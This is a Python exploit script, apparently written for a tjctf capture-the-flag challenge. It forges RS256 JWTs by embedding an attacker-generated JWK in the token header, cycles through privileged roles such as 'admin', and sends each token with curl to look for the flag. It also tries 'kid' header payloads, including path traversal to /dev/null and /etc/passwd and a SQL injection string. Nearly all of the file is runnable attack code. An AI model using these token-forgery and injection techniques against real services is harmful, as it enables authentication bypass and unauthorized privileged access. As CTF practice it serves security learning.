#!/usr/bin/env python3
"""JWT header injection: embed our own JWK in header, hope server uses it."""
import base64, json, subprocess, sys, urllib.request

URL = sys.argv[1] if len(sys.argv) > 1 else 'https://paper-trail-f50b12dac0fe793c.tjc.tf'

def b64url(d):
    if isinstance(d, dict): d = json.dumps(d, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(d).rstrip(b'=').decode()

from cryptography.hazmat.primitives.asymmetric import rsa, padding
from cryptography.hazmat.primitives import hashes, serialization

# Generate our own RSA key
print('Generating attacker RSA key...')
priv = rsa.generate_private_key(public_exponent=65537, key_size=2048)
pub = priv.public_key()
pn = pub.public_numbers()
n_b64 = base64.urlsafe_b64encode(pn.n.to_bytes((pn.n.bit_length()+7)//8, 'big')).rstrip(b'=').decode()
e_b64 = base64.urlsafe_b64encode(pn.e.to_bytes(3, 'big')).rstrip(b'=').decode()

jwk = {
    'kty': 'RSA',
    'kid': 'front-desk-2026',   # match server's kid
    'use': 'sig',
    'alg': 'RS256',
    'n': n_b64,
    'e': e_b64,
}

def sign_rs256(header, payload):
    h_b64 = b64url(header)
    p_b64 = b64url(payload)
    msg = f'{h_b64}.{p_b64}'.encode()
    sig = priv.sign(msg, padding.PKCS1v15(), hashes.SHA256())
    s_b64 = base64.urlsafe_b64encode(sig).rstrip(b'=').decode()
    return f'{h_b64}.{p_b64}.{s_b64}'

base_payload = {
    "iss":"paper-trail-office","aud":"paper-trail-visitors",
    "sub":"67181ec5e2442dee","name":"Alex","role":"admin",
    "iat":1779007434,"nbf":1779007434,"exp":1799999999
}

def test_token(token, label):
    r = subprocess.run(['curl','-sL', f'{URL}/drawer','-A','Mozilla/5.0',
                        '-b', f'paper_badge={token}'],
                       capture_output=True, text=True, timeout=15)
    body = r.stdout
    if 'tjctf{' in body:
        print(f'[{label}] *** FLAG ***\n{body[:2500]}')
        return True
    if 'rejected that badge' in body: msg = 'REJECTED'
    elif 'drawer stays shut' in body: msg = 'AUTH OK, role wrong'
    elif 'badge is required' in body: msg = 'NO COOKIE'
    else:
        idx = body.find('panel')
        msg = body[idx:idx+400] if idx>=0 else body[:200]
    print(f'[{label}] {msg[:300]}')
    return False

# Attack: jwk embedded in header
print('\n=== Attack: embedded jwk in header ===')
for role in ['admin','staff','clerk','auditor','manager','keeper','vault']:
    h = {'alg':'RS256','typ':'JWT','kid':'front-desk-2026','jwk':jwk}
    p = dict(base_payload); p['role'] = role
    token = sign_rs256(h, p)
    if test_token(token, f'jwk-embed role={role}'):
        sys.exit(0)

# Attack: jku header pointing to attacker URL
# (Need to host a JWKS publicly — skip if can't)
print('\n=== Attack: jku w/ self-host needed ===')

# Attack: kid path traversal / sql injection
print('\n=== Attack: kid manipulation ===')
for kid in ['../../../../../../dev/null', '/dev/null', '', '"; DROP TABLE--',
            '../../../../etc/passwd', 'front-desk-2026/../', None]:
    h = {'alg':'RS256','typ':'JWT'}
    if kid is not None: h['kid'] = kid
    p = dict(base_payload); p['role'] = 'admin'
    token = sign_rs256(h, p)
    if test_token(token, f'kid={kid!r}'):
        sys.exit(0)
